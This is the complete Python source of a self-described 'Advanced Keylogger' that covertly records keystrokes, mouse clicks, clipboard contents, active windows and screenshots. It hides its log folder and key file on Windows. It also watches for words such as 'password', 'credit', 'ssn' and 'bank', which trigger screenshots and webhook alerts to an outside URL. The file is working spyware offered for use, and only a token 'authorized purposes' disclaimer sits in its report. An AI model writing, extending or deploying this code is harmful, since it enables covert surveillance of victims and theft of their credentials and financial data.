import time
import threading
import os
import sys
import json
import hashlib
import base64
import sqlite3
from datetime import datetime, timedelta
from pathlib import Path
from collections import defaultdict
from dataclasses import dataclass, asdict
from typing import Dict, List, Optional, Any
import queue
import logging
import re

# Core dependencies
try:
    from pynput import keyboard, mouse
    from pynput.keyboard import Key, Controller as KeyboardController
    from pynput.mouse import Button, Controller as MouseController
except ImportError:
    print("Install required: pip install pynput")
    sys.exit(1)

# Optional but recommended
try:
    import pyperclip
    CLIPBOARD_AVAIL = True
except:
    CLIPBOARD_AVAIL = False

try:
    from PIL import ImageGrab, Image
    PILLOW_AVAIL = True
except:
    PILLOW_AVAIL = False

try:
    import requests
    WEBHOOK_AVAIL = True
except:
    WEBHOOK_AVAIL = False

try:
    from cryptography.fernet import Fernet
    CRYPTO_AVAIL = True
except:
    CRYPTO_AVAIL = False

# Attempt window capture
try:
    if sys.platform == "win32":
        import win32gui
        import win32process
        import psutil
        WIN_CAPTURE = True
    else:
        WIN_CAPTURE = False
except:
    WIN_CAPTURE = False

@dataclass
class KeyEvent:
    key: str
    timestamp: datetime
    window: str = ""
    process: str = ""
    modifiers: List[str] = None

@dataclass
class MouseEvent:
    event_type: str  # click, move, scroll
    x: int
    y: int
    button: str = ""
    timestamp: datetime = None

class AdvancedKeylogger:
    def __init__(self, config_file: str = "advanced_config.json"):
        self.config = self.load_config(config_file)
        self.setup_directories()
        
        # Generate session ID FIRST before anything else
        self.session_id = hashlib.md5(str(time.time()).encode()).hexdigest()[:8]
        
        # Then setup database (which needs session_id)
        self.setup_database()
        self.setup_encryption()
        
        # Data storage
        self.key_events: List[KeyEvent] = []
        self.mouse_events: List[MouseEvent] = []
        self.clipboard_history: List[Dict] = []
        self.screenshots: List[str] = []
        self.application_focus = {}
        
        # Queues untuk async processing
        self.event_queue = queue.Queue()
        self.screenshot_queue = queue.Queue()
        
        # Stats
        self.stats = {
            'keys_pressed': 0,
            'mouse_clicks': 0,
            'screenshots_taken': 0,
            'clipboard_copies': 0,
            'applications_used': set(),
            'start_time': datetime.now()
        }
        
        self.running = True
        self.lock = threading.Lock()
        
        # Setup logging
        self.setup_logging()
        
        # Start processors
        self.start_background_tasks()
        
    def load_config(self, config_file: str) -> dict:
        """Load advanced configuration"""
        default_config = {
            "security": {
                "encrypt_logs": False,
                "obfuscate_output": False,
                "password": "",
                "session_timeout": 3600
            },
            "capture": {
                "keyboard": True,
                "mouse": True,
                "clipboard": True,
                "screenshots": True,
                "window_titles": True,
                "microphone": False,
                "webcam": False
            },
            "screenshots": {
                "quality": 75,
                "interval": 60,
                "on_keyword": True,
                "on_click": False,
                "max_per_hour": 60
            },
            "webhook": {
                "enabled": False,
                "url": "",
                "send_on_keyword": True,
                "send_screenshots": False,
                "cooldown": 60
            },
            "keywords": {
                "high_priority": ["password", "login", "credit", "ssn", "bank", "secret", "key"],
                "medium_priority": ["email", "username", "phone", "address"],
                "low_priority": ["http", "https", "www", "com"]
            },
            "auto_save": {
                "interval": 10,
                "max_events": 100,
                "backup": True
            },
            "database": {
                "enabled": True,
                "cleanup_days": 30
            }
        }
        
        if os.path.exists(config_file):
            try:
                with open(config_file, 'r') as f:
                    user_config = json.load(f)
                    # Deep merge
                    for key in default_config:
                        if key in user_config:
                            if isinstance(default_config[key], dict):
                                default_config[key].update(user_config[key])
                            else:
                                default_config[key] = user_config[key]
            except:
                pass
        
        return default_config
    
    def setup_directories(self):
        """Setup directory structure"""
        dirs = {
            "base": "advanced_logs",
            "database": "advanced_logs/db",
            "screenshots": "advanced_logs/screenshots",
            "backup": "advanced_logs/backup",
            "temp": "advanced_logs/temp"
        }
        
        for dir_path in dirs.values():
            Path(dir_path).mkdir(parents=True, exist_ok=True)
            # Hidden folder on Windows
            if sys.platform == "win32" and dir_path == "advanced_logs":
                try:
                    os.system(f'attrib +h "{dir_path}"')
                except:
                    pass
        
        self.dirs = dirs
    
    def setup_database(self):
        """Setup SQLite database for efficient storage"""
        if not self.config["database"]["enabled"]:
            self.conn = None
            self.cursor = None
            return
        
        try:
            self.db_path = Path(self.dirs["database"]) / f"data_{self.session_id}.db"
            self.conn = sqlite3.connect(str(self.db_path), check_same_thread=False)
            self.cursor = self.conn.cursor()
            
            # Create tables
            self.cursor.execute('''
                CREATE TABLE IF NOT EXISTS keystrokes (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    session_id TEXT,
                    key_text TEXT,
                    window TEXT,
                    process TEXT,
                    timestamp DATETIME,
                    modifiers TEXT
                )
            ''')
            
            self.cursor.execute('''
                CREATE TABLE IF NOT EXISTS mouse_events (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    session_id TEXT,
                    event_type TEXT,
                    x INTEGER,
                    y INTEGER,
                    button TEXT,
                    timestamp DATETIME
                )
            ''')
            
            self.cursor.execute('''
                CREATE TABLE IF NOT EXISTS clipboard_data (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    session_id TEXT,
                    content TEXT,
                    timestamp DATETIME,
                    source_window TEXT
                )
            ''')
            
            self.cursor.execute('''
                CREATE TABLE IF NOT EXISTS screenshots (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    session_id TEXT,
                    filename TEXT,
                    timestamp DATETIME,
                    trigger_reason TEXT
                )
            ''')
            
            self.cursor.execute('''
                CREATE TABLE IF NOT EXISTS sessions (
                    session_id TEXT PRIMARY KEY,
                    start_time DATETIME,
                    end_time DATETIME,
                    key_count INTEGER,
                    screenshot_count INTEGER
                )
            ''')
            
            self.conn.commit()
            
            # Auto-save session to database
            self.cursor.execute(
                "INSERT INTO sessions (session_id, start_time, key_count, screenshot_count) VALUES (?, ?, ?, ?)",
                (self.session_id, datetime.now(), 0, 0)
            )
            self.conn.commit()
            
        except Exception as e:
            print(f"Database error: {e}")
            self.conn = None
            self.cursor = None
    
    def setup_encryption(self):
        """Setup encryption for sensitive data"""
        self.cipher = None
        if self.config["security"]["encrypt_logs"] and CRYPTO_AVAIL:
            try:
                key_file = Path("encryption_key.key")
                if key_file.exists():
                    with open(key_file, 'rb') as f:
                        key = f.read()
                else:
                    key = Fernet.generate_key()
                    with open(key_file, 'wb') as f:
                        f.write(key)
                    # Hide key file
                    if sys.platform == "win32":
                        try:
                            os.system(f'attrib +h "{key_file}"')
                        except:
                            pass
                self.cipher = Fernet(key)
            except Exception as e:
                print(f"Encryption setup error: {e}")
                self.cipher = None
    
    def setup_logging(self):
        """Setup logging system"""
        try:
            log_format = '%(asctime)s - %(levelname)s - %(message)s'
            logging.basicConfig(
                level=logging.INFO,
                format=log_format,
                handlers=[
                    logging.FileHandler(self.dirs["base"] + "/system.log"),
                    logging.StreamHandler()
                ]
            )
            self.logger = logging.getLogger(__name__)
        except Exception as e:
            print(f"Logging setup error: {e}")
            self.logger = None
    
    def get_active_window(self) -> tuple:
        """Get active window title and process name"""
        if not WIN_CAPTURE or not self.config["capture"]["window_titles"]:
            return ("Unknown", "Unknown")
        
        try:
            window = win32gui.GetForegroundWindow()
            title = win32gui.GetWindowText(window)
            _, pid = win32process.GetWindowThreadProcessId(window)
            process = psutil.Process(pid).name()
            return (title, process)
        except:
            return ("Unknown", "Unknown")
    
    def format_key_with_modifiers(self, key) -> tuple:
        """Format key with modifier detection"""
        modifiers = []
        key_text = ""
        
        try:
            if hasattr(key, 'char') and key.char:
                key_text = key.char
            else:
                key_name = str(key).replace('Key.', '').lower()
                special_map = {
                    'enter': '\n',
                    'space': ' ',
                    'tab': '\t',
                    'backspace': '<BACK>',
                    'delete': '<DEL>',
                    'ctrl': '<CTRL>',
                    'alt': '<ALT>',
                    'shift': '<SHIFT>',
                    'cmd': '<CMD>',
                    'up': '<UP>',
                    'down': '<DOWN>',
                    'left': '<LEFT>',
                    'right': '<RIGHT>'
                }
                key_text = special_map.get(key_name, f'<{key_name.upper()}>')
            
            return (key_text, modifiers)
        except:
            return (str(key), modifiers)
    
    def on_key_press(self, key):
        """Handle key press events"""
        try:
            window_title, process_name = self.get_active_window()
            key_text, modifiers = self.format_key_with_modifiers(key)
            
            event = KeyEvent(
                key=key_text,
                timestamp=datetime.now(),
                window=window_title,
                process=process_name,
                modifiers=modifiers
            )
            
            self.event_queue.put(('key', event))
            
            # Update stats
            with self.lock:
                self.stats['keys_pressed'] += 1
                self.stats['applications_used'].add(process_name)
            
            # Check for keywords
            self.check_for_keywords(key_text)
            
        except Exception as e:
            if hasattr(self, 'logger') and self.logger:
                self.logger.error(f"Error in on_key_press: {e}")
    
    def on_mouse_click(self, x, y, button, pressed):
        """Handle mouse clicks"""
        if not self.config["capture"]["mouse"]:
            return
        
        if pressed:
            event = MouseEvent(
                event_type='click',
                x=x,
                y=y,
                button=str(button),
                timestamp=datetime.now()
            )
            self.event_queue.put(('mouse', event))
            
            with self.lock:
                self.stats['mouse_clicks'] += 1
            
            # Screenshot on click if configured
            if self.config["screenshots"]["on_click"]:
                self.screenshot_queue.put(('mouse_click', None))
    
    def capture_clipboard(self):
        """Enhanced clipboard monitoring"""
        if not self.config["capture"]["clipboard"] or not CLIPBOARD_AVAIL:
            return
        
        last_content = ""
        while self.running:
            try:
                current = pyperclip.paste()
                if current and current != last_content and len(current) < 10000:
                    last_content = current
                    window_title, _ = self.get_active_window()
                    
                    clipboard_entry = {
                        'content': current,
                        'timestamp': datetime.now(),
                        'source': window_title,
                        'length': len(current)
                    }
                    
                    self.event_queue.put(('clipboard', clipboard_entry))
                    
                    with self.lock:
                        self.stats['clipboard_copies'] += 1
                    
                    # Check clipboard for sensitive data
                    for keyword in self.config["keywords"]["high_priority"]:
                        if keyword.lower() in current.lower():
                            if hasattr(self, 'logger') and self.logger:
                                self.logger.warning(f"Sensitive data in clipboard: {keyword}")
                            self.screenshot_queue.put(('clipboard_keyword', keyword))
                            break
                            
            except Exception as e:
                pass
            time.sleep(0.5)
    
    def capture_screenshots(self):
        """Advanced screenshot capture with compression"""
        if not self.config["capture"]["screenshots"] or not PILLOW_AVAIL:
            return
        
        last_capture = defaultdict(float)
        
        while self.running:
            try:
                current_time = time.time()
                
                # Check if we should capture
                should_capture = False
                trigger_reason = "periodic"
                
                # Periodic capture
                if current_time - last_capture['periodic'] >= self.config["screenshots"]["interval"]:
                    should_capture = True
                    last_capture['periodic'] = current_time
                
                # Check queue for triggers
                if not self.screenshot_queue.empty():
                    try:
                        trigger_type, trigger_data = self.screenshot_queue.get_nowait()
                        should_capture = True
                        trigger_reason = trigger_type
                        if trigger_data:
                            trigger_reason += f"_{trigger_data}"
                    except:
                        pass
                
                if should_capture:
                    # Check rate limit
                    hour_ago = current_time - 3600
                    recent = sum(1 for t in last_capture.values() if t > hour_ago)
                    
                    if recent < self.config["screenshots"]["max_per_hour"]:
                        filename = self.take_screenshot(trigger_reason)
                        if filename:
                            with self.lock:
                                self.stats['screenshots_taken'] += 1
                
            except Exception as e:
                if hasattr(self, 'logger') and self.logger:
                    self.logger.error(f"Screenshot error: {e}")
            
            time.sleep(1)
    
    def take_screenshot(self, reason: str = "manual") -> Optional[str]:
        """Take and save screenshot with compression"""
        try:
            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S_%f")[:-3]
            filename = f"screenshot_{timestamp}_{reason}.jpg"
            filepath = Path(self.dirs["screenshots"]) / filename
            
            # Take screenshot
            screenshot = ImageGrab.grab()
            
            # Compress and save
            quality = self.config["screenshots"]["quality"]
            screenshot.save(filepath, 'JPEG', quality=quality, optimize=True)
            
            # Store in database
            if self.config["database"]["enabled"] and self.cursor:
                try:
                    self.cursor.execute(
                        "INSERT INTO screenshots (session_id, filename, timestamp, trigger_reason) VALUES (?, ?, ?, ?)",
                        (self.session_id, filename, datetime.now(), reason)
                    )
                    self.conn.commit()
                except:
                    pass
            
            if hasattr(self, 'logger') and self.logger:
                self.logger.info(f"Screenshot saved: {filename} (reason: {reason})")
            return str(filepath)
            
        except Exception as e:
            if hasattr(self, 'logger') and self.logger:
                self.logger.error(f"Failed to take screenshot: {e}")
            return None
    
    def check_for_keywords(self, text: str):
        """Check for sensitive keywords with priority levels"""
        if not text:
            return
        
        text_lower = text.lower()
        
        # High priority
        for keyword in self.config["keywords"]["high_priority"]:
            if keyword in text_lower:
                if hasattr(self, 'logger') and self.logger:
                    self.logger.warning(f"HIGH PRIORITY keyword detected: {keyword}")
                self.screenshot_queue.put(('keyword_high', keyword))
                self.send_webhook(f"ALERT: {keyword} detected", priority="high")
                return
        
        # Medium priority
        for keyword in self.config["keywords"]["medium_priority"]:
            if keyword in text_lower:
                if hasattr(self, 'logger') and self.logger:
                    self.logger.info(f"Medium priority keyword: {keyword}")
                if self.config["screenshots"]["on_keyword"]:
                    self.screenshot_queue.put(('keyword_medium', keyword))
                break
    
    def send_webhook(self, message: str, priority: str = "normal"):
        """Send alert via webhook"""
        if not self.config["webhook"]["enabled"] or not WEBHOOK_AVAIL:
            return
        
        try:
            data = {
                "session_id": self.session_id,
                "timestamp": datetime.now().isoformat(),
                "message": message,
                "priority": priority,
                "stats": {
                    "keys": self.stats['keys_pressed'],
                    "screenshots": self.stats['screenshots_taken']
                }
            }
            
            # Don't block main thread
            threading.Thread(target=self._send_webhook_request, args=(data,), daemon=True).start()
            
        except Exception as e:
            if hasattr(self, 'logger') and self.logger:
                self.logger.error(f"Webhook error: {e}")
    
    def _send_webhook_request(self, data: dict):
        """Actually send webhook request"""
        try:
            response = requests.post(
                self.config["webhook"]["url"],
                json=data,
                timeout=5
            )
        except:
            pass
    
    def process_events(self):
        """Process events from queue"""
        batch = []
        last_save = time.time()
        
        while self.running:
            try:
                # Get event with timeout
                try:
                    event_type, event_data = self.event_queue.get(timeout=1)
                except queue.Empty:
                    # Check if we need to save
                    if time.time() - last_save > self.config["auto_save"]["interval"] and batch:
                        self.save_batch(batch)
                        batch = []
                        last_save = time.time()
                    continue
                
                batch.append((event_type, event_data))
                
                # Save if batch is large
                if len(batch) >= self.config["auto_save"]["max_events"]:
                    self.save_batch(batch)
                    batch = []
                    last_save = time.time()
                
                # Store in database immediately
                if self.config["database"]["enabled"] and self.cursor:
                    self.store_in_database(event_type, event_data)
                
            except Exception as e:
                if hasattr(self, 'logger') and self.logger:
                    self.logger.error(f"Event processing error: {e}")
        
        # Save remaining events
        if batch:
            self.save_batch(batch)
    
    def store_in_database(self, event_type: str, event_data: Any):
        """Store event in database"""
        if not self.cursor:
            return
            
        try:
            if event_type == 'key':
                self.cursor.execute(
                    "INSERT INTO keystrokes (session_id, key_text, window, process, timestamp, modifiers) VALUES (?, ?, ?, ?, ?, ?)",
                    (self.session_id, event_data.key, event_data.window, event_data.process, 
                     event_data.timestamp, str(event_data.modifiers))
                )
            elif event_type == 'mouse':
                self.cursor.execute(
                    "INSERT INTO mouse_events (session_id, event_type, x, y, button, timestamp) VALUES (?, ?, ?, ?, ?, ?)",
                    (self.session_id, event_data.event_type, event_data.x, event_data.y, 
                     event_data.button, event_data.timestamp)
                )
            elif event_type == 'clipboard':
                self.cursor.execute(
                    "INSERT INTO clipboard_data (session_id, content, timestamp, source_window) VALUES (?, ?, ?, ?)",
                    (self.session_id, event_data['content'][:1000], event_data['timestamp'], event_data['source'])
                )
            
            self.conn.commit()
        except Exception as e:
            if hasattr(self, 'logger') and self.logger:
                self.logger.error(f"Database error: {e}")
    
    def save_batch(self, batch: List):
        """Save batch to encrypted file"""
        try:
            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
            log_file = Path(self.dirs["base"]) / f"session_{self.session_id}_{timestamp}.log"
            
            content = f"=== Session {self.session_id} ===\n"
            content += f"Time: {datetime.now()}\n"
            content += f"Events: {len(batch)}\n\n"
            
            for event_type, event_data in batch[:100]:
                if event_type == 'key':
                    content += f"[KEY] {event_data.timestamp}: {event_data.key} [{event_data.process}]\n"
                elif event_type == 'mouse':
                    content += f"[MOUSE] {event_data.timestamp}: {event_data.event_type} at ({event_data.x},{event_data.y})\n"
                elif event_type == 'clipboard':
                    content += f"[CLIPBOARD] {event_data['timestamp']}: {event_data['content'][:100]}\n"
            
            # Encrypt if enabled
            if self.cipher:
                content = self.cipher.encrypt(content.encode()).decode()
            
            with open(log_file, 'a', encoding='utf-8') as f:
                f.write(content)
                
        except Exception as e:
            if hasattr(self, 'logger') and self.logger:
                self.logger.error(f"Save batch error: {e}")
    
    def generate_report(self):
        """Generate comprehensive report"""
        try:
            report_file = Path(self.dirs["base"]) / f"report_{self.session_id}.html"
            
            duration = datetime.now() - self.stats['start_time']
            
            html_content = f"""
            <!DOCTYPE html>
            <html>
            <head>
                <title>Keylogger Report - Session {self.session_id}</title>
                <style>
                    body {{ font-family: Arial, sans-serif; margin: 20px; background: #f0f0f0; }}
                    .container {{ max-width: 800px; margin: auto; background: white; padding: 20px; border-radius: 10px; }}
                    h1 {{ color: #333; }}
                    .stat {{ background: #e0e0e0; padding: 10px; margin: 10px 0; border-radius: 5px; }}
                    .stat-value {{ font-size: 24px; font-weight: bold; color: #007bff; }}
                    .alert {{ background: #ff4444; color: white; padding: 10px; border-radius: 5px; }}
                </style>
            </head>
            <body>
                <div class="container">
                    <h1>Advanced Keylogger Report</h1>
                    <div class="stat">
                        <strong>Session ID:</strong> {self.session_id}<br>
                        <strong>Duration:</strong> {duration}<br>
                        <strong>Start Time:</strong> {self.stats['start_time']}<br>
                        <strong>End Time:</strong> {datetime.now()}
                    </div>
                    
                    <div class="stat">
                        <h3>Statistics</h3>
                        <div class="stat-value">Keys Pressed: {self.stats['keys_pressed']}</div>
                        <div class="stat-value">Mouse Clicks: {self.stats['mouse_clicks']}</div>
                        <div class="stat-value">Screenshots: {self.stats['screenshots_taken']}</div>
                        <div class="stat-value">Clipboard Copies: {self.stats['clipboard_copies']}</div>
                        <div class="stat-value">Applications: {len(self.stats['applications_used'])}</div>
                    </div>
                    
                    <div class="stat">
                        <h3>Applications Used</h3>
                        <ul>
                            {''.join([f'<li>{app}</li>' for app in sorted(self.stats['applications_used'])[:20]])}
                        </ul>
                    </div>
                    
                    <div class="alert">
                        <strong>⚠️ Disclaimer:</strong> This report was generated by an advanced monitoring tool.
                        Use only for authorized purposes.
                    </div>
                </div>
            </body>
            </html>
            """
            
            with open(report_file, 'w', encoding='utf-8') as f:
                f.write(html_content)
            
            if hasattr(self, 'logger') and self.logger:
                self.logger.info(f"Report generated: {report_file}")
            return str(report_file)
        except Exception as e:
            print(f"Report generation error: {e}")
            return None
    
    def start_background_tasks(self):
        """Start all background threads"""
        threads = [
            threading.Thread(target=self.process_events, daemon=True),
            threading.Thread(target=self.capture_clipboard, daemon=True),
            threading.Thread(target=self.capture_screenshots, daemon=True),
        ]
        
        for thread in threads:
            thread.start()
    
    def on_release(self, key):
        """Stop on ESC"""
        if key == keyboard.Key.esc:
            self.stop()
            return False
    
    def run(self):
        """Main execution"""
        print("""
╔══════════════════════════════════════════════════════════════╗
║                    ADVANCED KEYLOGGER v2.0                   ║
╠══════════════════════════════════════════════════════════════╣
║  Features:                                                   ║
║  ✓ Real-time keyboard & mouse monitoring                    ║
║  ✓ Clipboard tracking                                        ║
║  ✓ Screenshot capture on triggers                           ║
║  ✓ SQLite database storage                                  ║
║  ✓ Webhook alerts                                           ║
║  ✓ Encrypted logs (optional)                                ║
║  ✓ Window/process tracking                                  ║
╚══════════════════════════════════════════════════════════════╝
        """)
        
        print(f"Session ID: {self.session_id}")
        print(f"Log Directory: {Path(self.dirs['base']).absolute()}")
        print(f"Capture Mode: {'ADVANCED' if WIN_CAPTURE else 'BASIC'}")
        print("\nPress 'ESC' to stop monitoring...\n")
        
        # Start keyboard listener with release handler
        with keyboard.Listener(
            on_press=self.on_key_press,
            on_release=self.on_release
        ) as kb_listener:
            with mouse.Listener(
                on_click=self.on_mouse_click
            ) as ms_listener:
                try:
                    kb_listener.join()
                    ms_listener.join()
                except KeyboardInterrupt:
                    self.stop()
    
    def stop(self):
        """Stop all monitoring"""
        self.running = False
        print("\nStopping keylogger...")
        
        # Update session in database
        if self.config["database"]["enabled"] and self.cursor:
            try:
                self.cursor.execute(
                    "UPDATE sessions SET end_time=?, key_count=?, screenshot_count=? WHERE session_id=?",
                    (datetime.now(), self.stats['keys_pressed'], self.stats['screenshots_taken'], self.session_id)
                )
                self.conn.commit()
                self.conn.close()
            except:
                pass
        
        # Generate report
        report = self.generate_report()
        
        print(f"\n{'='*60}")
        print("KEYLOGGER STOPPED")
        print(f"{'='*60}")
        print(f"Session ID: {self.session_id}")
        print(f"Total Keystrokes: {self.stats['keys_pressed']}")
        print(f"Total Screenshots: {self.stats['screenshots_taken']}")
        if report:
            print(f"Report saved: {report}")
        print(f"Logs location: {Path(self.dirs['base']).absolute()}")
        print(f"{'='*60}\n")

def main():
    """Main entry point"""
    # Check dependencies
    missing = []
    if not CLIPBOARD_AVAIL:
        missing.append("pyperclip")
    if not PILLOW_AVAIL:
        missing.append("Pillow")
    
    if missing:
        print(f"Optional dependencies missing: {', '.join(missing)}")
        print("Install with: pip install " + " ".join(missing))
    
    # Run keylogger
    try:
        keylogger = AdvancedKeylogger()
        keylogger.run()
    except Exception as e:
        print(f"Error: {e}")
        import traceback
        traceback.print_exc()
        input("\nPress Enter to exit...")

if __name__ == "__main__":
    main()
